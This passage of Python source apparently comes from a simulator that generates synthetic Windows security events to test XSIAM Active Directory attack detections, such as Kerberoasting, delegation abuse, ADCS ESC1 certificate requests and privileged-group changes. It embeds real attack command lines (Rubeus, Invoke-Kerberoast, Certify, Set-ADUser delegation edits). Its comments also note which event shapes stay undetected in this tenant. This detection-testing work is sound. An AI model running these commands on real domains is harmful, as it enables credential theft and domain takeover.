    domain = _get_domain(config)
    dc_host = _get_dc_hostname(config)
    dns_domain_upper = dns_domain.upper()
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)

    variant = random.choices(
        ["dc", "krbtgt"],
        weights=[55, 45], k=1)[0]

    if variant == "krbtgt":
        target_spn_template = random.choice(_DELEGATION_TARGETS_KRBTGT)
        target_spn = target_spn_template.format(
            dns_domain_upper=dns_domain_upper, dns_domain=dns_domain)
    else:
        target_spn_template = random.choice(_DELEGATION_TARGETS_DC)
        target_spn = target_spn_template.format(
            dc_host=dc_host, dns_domain=dns_domain)

    victim_acct = random.choice(_SERVICE_ACCOUNT_SAMS)
    victim_dn = f"CN={victim_acct},CN=Users,{base_dn}"
    victim_guid = "{" + str(uuid.uuid4()) + "}"

    events = []
    t = time.time()

    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "Set-ADUser {victim_acct} '
         f"-Add @{{'msDS-AllowedToDelegateTo'='{target_spn}'}} "
         f'-TrustedToAuthForDelegation $true"'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "Set-ADAccountControl -Identity {victim_acct} '
         f'-TrustedToAuthForDelegation $true; '
         f"Set-ADUser {victim_acct} -Add @{{'msDS-AllowedToDelegateTo'='{target_spn}'}}\""),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    # 5136: msDS-AllowedToDelegateTo — add only (no prior value to delete)
    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=victim_dn,
        object_class="user",
        object_guid=victim_guid,
        attribute_name="msDS-AllowedToDelegateTo",
        attribute_value=target_spn,
        attribute_syntax_oid="2.5.5.12",
        operation_type="%%14674",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += 0.02

    # 5136: userAccountControl delete/add pair (512 → 16777728)
    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=victim_dn,
        object_class="user",
        object_guid=victim_guid,
        attribute_name="userAccountControl",
        attribute_value="512",
        attribute_syntax_oid="2.5.5.9",
        operation_type="%%14675",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += 0.001
    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=victim_dn,
        object_class="user",
        object_guid=victim_guid,
        attribute_name="userAccountControl",
        attribute_value="16777728",
        attribute_syntax_oid="2.5.5.9",
        operation_type="%%14674",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += 0.05

    victim_sid = f"{_SYNTH_DOMAIN_SID}-{random.randint(1100, 9999)}"
    events.append(json.dumps(_build_4738(
        u, config,
        target_username=victim_acct,
        target_sid=victim_sid,
        sam_account_name=victim_acct,
        old_uac_value="0x200",
        new_uac_value="0x1000200",
        uac_control="%%2098",
        allowed_to_delegate=target_spn,
        logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 3.0)

    fake_svc_user = {**u, "username": victim_acct}
    events.append(json.dumps(_build_4769(fake_svc_user, config,
                                         service_spn=target_spn,
                                         encryption="0x12",
                                         ip_override=u.get("ip"),
                                         ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_multiple_service_tickets(config, session_context):
    """A user requested multiple service tickets — volume-based Kerberoasting.

    XSIAM detectors targeted (both Identity Analytics, both fed by the Windows
    Event Collector, both 10-minute test period, both deduplicated for 1 day
    per user — so a re-fire for the same user inside 24h is suppressed):
      - "A user requested multiple service tickets"
        variation "Abnormal issuance of service tickets to a user"
      - "A user received multiple weakly encrypted service tickets"
        variation "Abnormal issuance of weakly encrypted service tickets to a user"

    Both count 4769 events grouped by the requesting user.  Two things decide
    whether they fire:
      - breadth: the number of DISTINCT services associated with *user* accounts.
        Tickets issued to computer accounts (ServiceName ending in "$") are
        ordinary Kerberos traffic and are filtered out, so every target here is
        an SPN-bearing service account from _KERBEROAST_SPNS (1:1 SPN→account).
      - weak encryption: RC4-HMAC (0x17) on every ticket, which is what
        Kerberoasting tools request to get crackable hashes.

    Sequence:
      1. Attacker authenticates → 4768 TGT (normal AES, krbtgt)
      2. DC-side 4624 + endpoint 4624 + 4672
      3. 4688 Rubeus / PowerShell kerberoast tool
      4. Burst of 40-55 4769 TGS requests, RC4 (0x17), TicketOptions 0x40810000,
         each to a DISTINCT service account — KEY TRIGGER
      5. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    src_ip = u.get("ip") or "10.0.0.1"

    num_tickets = random.randint(40, min(55, len(_KERBEROAST_SPNS)))
    targets = random.sample(_KERBEROAST_SPNS, k=num_tickets)

    events = []
    t = time.time() - len(targets) * 2

    logon_id = _new_logon_id()
    logon_guid = _new_logon_guid()

    events.append(json.dumps(_build_4768(u, config, ip_override=src_ip, ts=t)))
    t += 1.0
    events.append(json.dumps(_dc_logon_event(u, config, ip_override=src_ip,
                                             logon_id=logon_id, ts=t)))
    t += 1.2
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         logon_guid=logon_guid,
                                         ip_override=src_ip,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Users\\Public\\Rubeus.exe",
         "C:\\Users\\Public\\Rubeus.exe kerberoast /rc4opsec /format:hashcat /nowrap"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -ep bypass -c \"Get-ADUser -Filter {ServicePrincipalName -ne '$null'} "
         "-Properties ServicePrincipalName | ForEach { Add-Type -AssemblyName System.IdentityModel; "
         "New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken "
         "-ArgumentList $_.ServicePrincipalName[0] }\""),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -ep bypass -c \"Import-Module .\\GetUserSPNs.ps1; "
         "Invoke-Kerberoast -OutputFormat Hashcat\""),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    for spn in targets:
        ev = _build_4769(u, config, service_spn=spn, encryption="0x17",
                         ip_override=src_ip, ts=t)
        ev["event_data"]["LogonGuid"] = logon_guid
        # One service account == one SID.  _build_4769 derives ServiceSid from
        # the SPN string, which hands the same account a different SID per SPN.
        ev["event_data"]["ServiceSid"] = _stable_user_sid(
            ev["event_data"]["ServiceName"])
        events.append(json.dumps(ev))
        t += random.uniform(0.3, 0.8)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(60, 300)
    session = _pop_open_session(u["hostname"], u["username"])
    if session:
        events.append(json.dumps(_build_4634(session, config, ts=t)))

    return events


def _threat_priv_group_add_remove(config, session_context):
    """User added to a privileged group and removed shortly after.

    Three XSIAM variants (all triggered by the same event pattern):
      - "User added to a privileged group and removed" (Low)
      - "Rare privileged group addition and removal" (Medium)
      - "User added to a group and removed the added user" (Low)

    The detection fires when a user is added to a privileged group (4728/4732/4756)
    and then removed (4729/4733/4757) within a short window — typically minutes.

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4688 PowerShell / net.exe process creation
      3. 4728/4732/4756 member added to privileged group — KEY TRIGGER
      4. Short dwell time (30s-5min) — attacker uses elevated access
      5. 4729/4733/4757 member removed from privileged group — KEY TRIGGER
      6. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    _peers = _peer_windows_users(session_context, u["username"], need=1)
    victim = random.choice(_peers) if _peers else None
    if not victim:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)

    # Builtin\Administrators is deliberately excluded. It is a machine-local BUILTIN alias
    # (S-1-5-32-544, TargetDomainName="Builtin") with no domain SID prefix, and XSIAM's
    # Identity Analytics resolves the added-to group as a domain principal — the live alert
    # text reads "The group is on the domain EXAMPLECORP". Every LogSim add event using a
    # domain-prefixed group SID fired an alert (Domain Admins/512 via 4728, Enterprise
    # Admins/519 via 4756, SMS Admins/1200 via 4732); the only run that drew Administrators
    # produced 4732+4733 and total silence. The event ID is not the discriminator — the
    # group identity is.
    group_name = random.choice(["Domain Admins", "Enterprise Admins"])
    grp = _PRIVILEGED_GROUPS[group_name]
    add_eid = grp["event_id"]
    remove_eid = grp["remove_id"]

    is_machine = random.random() < 0.3
    if is_machine:
        member_name = f"CN={victim['hostname']},CN=Computers,{base_dn}"
        member_sid = _stable_user_sid(victim["hostname"])
    else:
        member_name = f"CN={victim['username']},CN=Users,{base_dn}"
        member_sid = _stable_user_sid(victim["username"])

    # The whole add -> dwell -> remove arc is BACKDATED so the removal lands at roughly
    # "now" rather than in the future. The previous form started at time.time() and then
    # padded to t0 + dwell + 60, shipping the removal with a time_created 16-46 minutes
    # ahead of wall clock — something no real WEC source does, and which no pair
    # correlation can act on. dwell is shortened so the removal falls inside a plausible
    # "shortly after" window and inside the harness's alert SLA.
    dwell = random.uniform(300.0, 600.0)
    events = []
    start_ts = time.time() - dwell - 90.0
    t = start_ts

    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    if group_name == "Administrators":
        cmd = f'net localgroup Administrators {victim["username"]} /add'
    else:
        cmd = (f'powershell.exe -ep bypass -c "Add-ADGroupMember '
               f"-Identity '{group_name}' -Members '{victim['username']}'\"")
    tool = ("C:\\Windows\\System32\\net.exe" if "net " in cmd
            else "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
    events.append(json.dumps(_build_4688(u, config, process_name=tool,
                                         command_line=cmd,
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    add_builder = _ADD_BUILDERS[add_eid]
    events.append(json.dumps(add_builder(
        u, config,
        member_name=member_name,
        member_sid=member_sid,
        target_group=group_name,
        target_sid=grp["sid"],
        logon_id=logon_id, ts=t)))

    # ── Attacker dwell time: use the elevated access before removing tracks ──
    # (dwell is drawn above, before the backdated start_ts is computed from it)
    t += random.uniform(30.0, 120.0)

    # Attacker logs into other machines with the elevated account
    victim_u = {**victim, "ip": u.get("ip")}
    # session_context.values() are raw profile dicts (keyed on primary_os_type); only
    # get_user_by_name() -- via _get_windows_users() -- returns the resolved user_info
    # shape carrying hostname/username. The old comprehension therefore always produced
    # an empty pool and the whole lateral-movement block was dead code (the failing run
    # ingested exactly 4624 x2 / 4672 x1: zero lateral iterations).
    _lateral_pool = [p for p in _get_windows_users(session_context)
                     if p.get("hostname") and p["username"] != u["username"]]
    lateral_targets = random.sample(
        _lateral_pool,
        k=min(random.randint(1, 3), len(_lateral_pool))) if _lateral_pool else []
    for tgt in lateral_targets:
        tgt_host = tgt.get("hostname", "WKS-TEMP")
        events.append(json.dumps(_build_4624(victim_u, config, logon_type=3,
                                             auth_pkg=_KRB_PACKAGE,
                                             ip_override=u.get("ip"),
                                             ts=t)))
        t += random.uniform(5.0, 15.0)
        events.append(json.dumps(_build_4672(victim_u, config,
                                             logon_id=_new_logon_id(),
                                             is_admin=True, ts=t)))
        t += random.uniform(60.0, 180.0)

    # Attacker runs recon or data access under the elevated session
    recon_cmds = [
        ("C:\\Windows\\System32\\net.exe",
         "net group \"Domain Admins\" /domain"),
        ("C:\\Windows\\System32\\net.exe",
         "net group \"Enterprise Admins\" /domain"),
        ("C:\\Windows\\System32\\nltest.exe",
         "nltest /dclist:examplecorp.local"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -c \"Get-ADUser -Filter * -Properties AdminCount "
         "| Where-Object {$_.AdminCount -eq 1}\""),
        ("C:\\Windows\\System32\\cmd.exe",
         "cmd.exe /c dir \\\\fs01\\finance$ /s"),
    ]
    for recon_tool, recon_cmd in random.sample(recon_cmds, k=random.randint(2, 3)):
        events.append(json.dumps(_build_4688(u, config, process_name=recon_tool,
                                             command_line=recon_cmd,
                                             logon_id=logon_id, ts=t)))
        t += random.uniform(10.0, 30.0)
        events.append(json.dumps(_build_4689(u, config, process_name=recon_tool,
                                             logon_id=logon_id, ts=t)))
        t += random.uniform(60.0, 180.0)

    # TGS request using the elevated privileges
    events.append(json.dumps(_build_4769(victim_u, config,
                                         service_spn=f"cifs/{_get_dc_hostname(config)}",
                                         encryption="0x12",
                                         ip_override=u.get("ip"),
                                         ts=t)))
    t += random.uniform(2.0, 5.0)

    # Land the removal a full dwell after the addition, but never in the future: the
    # interior pacing above can overrun dwell when several lateral/recon iterations are
    # drawn, so clamp to just before wall clock.
    t = min(max(t, start_ts + dwell), time.time() - 5.0)

    # ── Remove from group to cover tracks ──
    remove_builder = _REMOVE_BUILDERS[remove_eid]
    events.append(json.dumps(remove_builder(
        u, config,
        member_name=member_name,
        member_sid=member_sid,
        target_group=group_name,
        target_sid=grp["sid"],
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=tool,
                                         logon_id=logon_id, ts=t)))
    return events


# The account that must *submit* the request. Verified 2026-11-16: the tenant's
# analytic fires on a sensitive Requester regardless of the requested subject, and
# only the built-in Administrator is *known* to be classified as sensitive here
# (the same inventory rule that made password_never_expires target Administrator).
# The requested subject is deliberately an ordinary user, chosen fresh each run,
# because the Low variation also requires the (requester, subject) pair to be
# novel over 30 days.
_PRIV_CERT_REQUESTER = "Administrator"


def _threat_priv_cert_request(config, session_context):
    r"""Privileged certificate request via certificate template (ADCS ESC attacks).

    Verified live 2026-11-16 (alert 799505, Low). The tenant's analytic fires when
    the *Requester* is a sensitive account, whatever the certificate is issued to:
    "A privileged certificate was requested by EXAMPLECORP\Administrator via
    certificate template. ... This certificate was issued for CN=<ordinary user>.
    ... This requester is a sensitive user."

    The same shape with a normal requester and a privileged subject (attempt 1)
    and the requester/subject permutations (attempt 2, burst B) raised nothing.

    Sequence:
      1. Administrator authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4688 Certify.exe / certreq.exe process creation
      3. 4898 the CA loads an ESC1 template (enrollee supplies subject)
      4. 4886 request received, 4887 issued to an ordinary user
      5. 4768 PKINIT TGT request as the certificate subject
      6. 4689 process exit

    Not emitted: the Medium "denied" variation (4886 + 4888). It was never probed,
    and the issued path is the one verified to fire.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)

    # Requester = the sensitive account; subject = an ordinary user. Reversing these
    # (privileged subject, normal requester) is silent in this tenant.
    requester = {**u, "username": _PRIV_CERT_REQUESTER}
    subject = u["username"]
    san_value = f"{subject}@{dns_domain}"
    cert_base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))
    subject_dn = f"CN={subject},CN=Users,{cert_base_dn}"

    template = random.choice(_CERT_TEMPLATES_VULNERABLE)

    events = []
    t = time.time()

    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(requester, config,
                                             ip_override=requester.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(requester, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(requester, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    # Both tools put CertificateTemplate/san into the request attributes, which is
    # what the CA echoes in 4886/4887 and what the tenant analytic parses. The
    # PowerShell `Get-Certificate` (DCOM/RPC) path is deliberately not used: it
    # records only the cdc/rmd/ccm triple and does not fire the analytic.
    tool = random.choice([
        ("C:\\Users\\Public\\Certify.exe",
         f"Certify.exe request /ca:{_get_ca_hostname(config)} "
         f"/template:{template} /altname:{subject}"),
        ("C:\\Windows\\System32\\certreq.exe",
         f"certreq.exe -submit -attrib \"CertificateTemplate:{template}"
         f"\\nsan:upn={san_value}\" request.req"),
    ])
    events.append(json.dumps(_build_4688(requester, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    request_id = str(random.randint(100, 99999))

    # 4898 first: the CA loads the template. This is the only event that tells XSIAM the
    # template is abusable (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT + no manager approval +
    # Client Auth EKU + Authenticated Users enroll = ESC1), and it is in XSIAM's Object
    # Access intake list. Without it the request events describe an enrollment against a
    # template the tenant has no reason to consider vulnerable.
    events.append(json.dumps(_build_4898(requester, config, template_name=template,
                                         enrollee_supplies_subject=True, ts=t)))
    t += random.uniform(0.1, 0.4)

    # 4886 — CA received the request
    events.append(json.dumps(_build_4886(requester, config,
                                         template_name=template,
                                         request_id=request_id,
                                         san_override=san_value,
                                         san_kind="upn",
                                         client_process=os.path.basename(tool[0]),
                                         ts=t)))
    t += random.uniform(0.1, 0.5)

    # 4887 — issued. This is the record that states both Requester and the issued
    # certificate's Subject, which is what the analytic reports.
    events.append(json.dumps(_build_4887(requester, config,
                                         template_name=template,
                                         request_id=request_id,
                                         san_override=san_value,
                                         san_kind="upn",
                                         subject_dn=subject_dn,
                                         client_process=os.path.basename(tool[0]),
                                         ts=t)))
    t += random.uniform(2.0, 5.0)

    # Attacker uses the cert for a PKINIT TGT request as the certificate subject.
    # preauth_type 15 (PA-PK-AS-REP_OLD) is the smart-card/PKINIT code; leaving the
    # default 2 would render a password pre-auth record that also carries cert fields.
    cert_user = {**u, "username": subject}
    events.append(json.dumps(_build_4768(cert_user, config,
                                         ip_override=u.get("ip"),
                                         cert_issuer=f"{_get_domain(config)}-CA01-CA",
                                         cert_serial="6100000005a4b31a47c8b1ae9f000000000005",
                                         cert_thumbprint=_random_ski().replace(" ", ""),
                                         preauth_type="15",
                                         preauth_encryption="0x12",
                                         ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(requester, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


# Tier 1 threat generators: account lifecycle detections

_SUSPICIOUS_ACCOUNT_PREFIXES = [
    "svc_", "tmp_", "test_", "backup_", "admin_", "sys_", "sql_",
    "dev_", "staging_", "deploy_", "audit_", "helpdesk_",
]

_HIDDEN_USER_SUFFIXES = ["$", ""]


def _threat_suspicious_account_creation(config, session_context):
    """Rapid creation of multiple user accounts from a single session.

    Detection targets:
      - "Multiple suspicious user accounts created" (5+ in short window)
      - "Suspicious domain user account creation" (unusual creator)
      - "Short-lived user account" (created then deleted within minutes)
      - "Local user account creation" / "Local user account creation by machine account"
      - "Suspicious hidden user created" (trailing $ in SAM name)

    Sequence:
      1. Attacker authenticates → DC 4624 + endpoint 4624 + 4672
      2. 4688 net.exe/PowerShell (account creation tool)
      3. Rapid-fire 4720 (user created) × 5–10 accounts
      4. 4722 (account enabled) for each
      5. Optionally 4726 (account deleted) for 1-2 accounts (short-lived)
      6. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))

    t += random.uniform(3.0, 8.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe",
         "net user /add /domain"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         'powershell.exe -c "New-ADUser"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(0.5, 1.5)

    num_accounts = random.randint(5, 10)
    created_accounts = []

    for i in range(num_accounts):
        prefix = random.choice(_SUSPICIOUS_ACCOUNT_PREFIXES)
        suffix = random.choice(_HIDDEN_USER_SUFFIXES)
        acct_num = random.randint(100, 9999)
        acct_name = f"{prefix}{acct_num}{suffix}"
        acct_rid = random.randint(2001, 9999)
        acct_sid = f"{_SYNTH_DOMAIN_SID}-{acct_rid}"

        events.append(json.dumps(_build_4720(u, config,
                                             target_username=acct_name,
                                             target_sid=acct_sid,
                                             upn=f"{acct_name.rstrip('$')}@{dns_domain}",
                                             logon_id=logon_id, ts=t)))
        t += random.uniform(0.3, 1.0)

        events.append(json.dumps(_build_4722(u, config,
                                             target_username=acct_name,
                                             target_sid=acct_sid,
                                             logon_id=logon_id, ts=t)))
        t += random.uniform(0.2, 0.8)

        created_accounts.append((acct_name, acct_sid))

    short_lived_count = random.randint(1, min(3, num_accounts))
    short_lived = random.sample(created_accounts, short_lived_count)
    t += random.uniform(30.0, 120.0)
    for acct_name, acct_sid in short_lived:
        events.append(json.dumps(_build_4726(u, config,
                                             target_username=acct_name,
                                             target_sid=acct_sid,
                                             logon_id=logon_id, ts=t)))
        t += random.uniform(0.3, 0.8)

    t += random.uniform(1.0, 3.0)
    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_mass_account_deletion(config, session_context):
    """Bulk deletion of user accounts.

    Detection targets:
      - "Multiple user accounts deleted" (5+ in short window)

    Sequence:
      1. Attacker authenticates → DC 4624 + endpoint 4624 + 4672
      2. 4688 process creation
      3. Rapid-fire 4726 (account deleted) × 5–8 accounts
      4. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))

    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe",
         "net user /delete /domain"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         'powershell.exe -c "Remove-ADUser"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(0.5, 1.5)

    num_deletions = random.randint(5, 8)
    for i in range(num_deletions):
        prefix = random.choice(_SUSPICIOUS_ACCOUNT_PREFIXES)
        acct_num = random.randint(100, 9999)
        acct_name = f"{prefix}{acct_num}"
        acct_rid = random.randint(2001, 9999)
        acct_sid = f"{_SYNTH_DOMAIN_SID}-{acct_rid}"

        events.append(json.dumps(_build_4726(u, config,
                                             target_username=acct_name,
                                             target_sid=acct_sid,
                                             logon_id=logon_id, ts=t)))
        t += random.uniform(0.3, 1.0)

    t += random.uniform(1.0, 3.0)
    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


# Only accounts whose sensitivity XSIAM could plausibly derive on its own. The built-in
# Administrator (well-known RID 500) and krbtgt (RID 502) carry their identity in the SID.
# "DSRM_Admin" was an invented name that _stable_user_sid() maps to an ordinary hashed
# RID, so Identity Analytics saw a plain domain user — one draw in three could never fire
# "Sensitive account password reset attempt" regardless of event shape.
_SENSITIVE_ACCOUNTS_FOR_RESET = [
    "Administrator", "krbtgt",
]


def _threat_sensitive_password_reset(config, session_context):
    """Non-admin user resets password of a sensitive account (Administrator, krbtgt).

    Detection targets:
      - "Sensitive account password reset attempt"

    Sequence:
      1. Attacker authenticates → DC 4624 + endpoint 4624
      2. 4688 process creation (net.exe or powershell)
      3. 4724 password reset for sensitive account
      4. 4738 account changed (PasswordLastSet updated)
      5. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    target_acct = random.choice(_SENSITIVE_ACCOUNTS_FOR_RESET)
    if target_acct == "krbtgt":
        target_sid = f"{_SYNTH_DOMAIN_SID}-502"
    elif target_acct == "Administrator":
        target_sid = f"{_SYNTH_DOMAIN_SID}-500"
    else:
        target_sid = _stable_user_sid(target_acct)

    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))

    t += random.uniform(3.0, 8.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe",
         f'net user {target_acct} * /domain'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Set-ADAccountPassword -Identity \'{target_acct}\' -Reset"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(0.5, 2.0)
    events.append(json.dumps(_build_4724(u, config,
                                         target_username=target_acct,
                                         target_sid=target_sid,
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(0.1, 0.5)
    events.append(json.dumps(_build_4738(u, config,
                                         target_username=target_acct,
                                         target_sid=target_sid,
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(1.0, 3.0)
    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


# The Low variation ("A sensitive account was modified to password never
# expires") needs the target to be in a sensitive built-in group *according to the
# tenant's identity inventory*, not according to an event we can send. A
# 2026-11-16 probe showed only the built-in Administrator qualifies here: the
# identical 4738 flag delta for krbtgt (RID 502) and for svc_sql_prod /
# svc_exchange raised nothing, and no group-add event ever places those service
# accounts in a privileged group. Choosing randomly from that set (the previous
# behaviour) made most runs silent, so this generator always targets
# Administrator.
_PNE_TARGET_ACCOUNT = "Administrator"


def _threat_password_never_expires(config, session_context):
    """Account modified to set the password-never-expires flag.

    Detection targets:
      - "A user account was modified to password never expires" (base variation,
        Informational). Per the XSIAM Analytics Alert Reference this variation has NO
        sensitivity precondition — a single correctly encoded 4738 is enough.
      - The "A sensitive account was modified to password never expires" variation (Low)
        additionally requires the target to be a member of a sensitive built-in AD group,
        which XSIAM resolves from its own identity inventory, not from a group-add event
        emitted seconds earlier in the same burst. In this tenant only the built-in
        Administrator satisfies that (see `_PNE_TARGET_ACCOUNT`), so that is the target.

    Sequence:
      1. Attacker authenticates → DC 4624 + endpoint 4624 + 4672
      2. 4688 process creation
      3. 4738 account changed — OldUacValue=0x10, NewUacValue=0x210,
         UserAccountControl=%%2089 (SAM USER_DONT_EXPIRE_PASSWORD added)
      4. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    target_acct = _PNE_TARGET_ACCOUNT
    target_sid = f"{_SYNTH_DOMAIN_SID}-500"

    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))

    t += random.uniform(3.0, 8.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe",
         f'net user {target_acct} /expires:never /domain'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Set-ADUser -Identity \'{target_acct}\' '
         f'-PasswordNeverExpires $true"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(0.5, 2.0)

    # No group-membership event here. The base variation of "A user account was modified
    # to password never expires" (Informational) has no sensitivity precondition, and a
    # 4728 emitted seconds earlier cannot reclassify the target in XSIAM's identity model
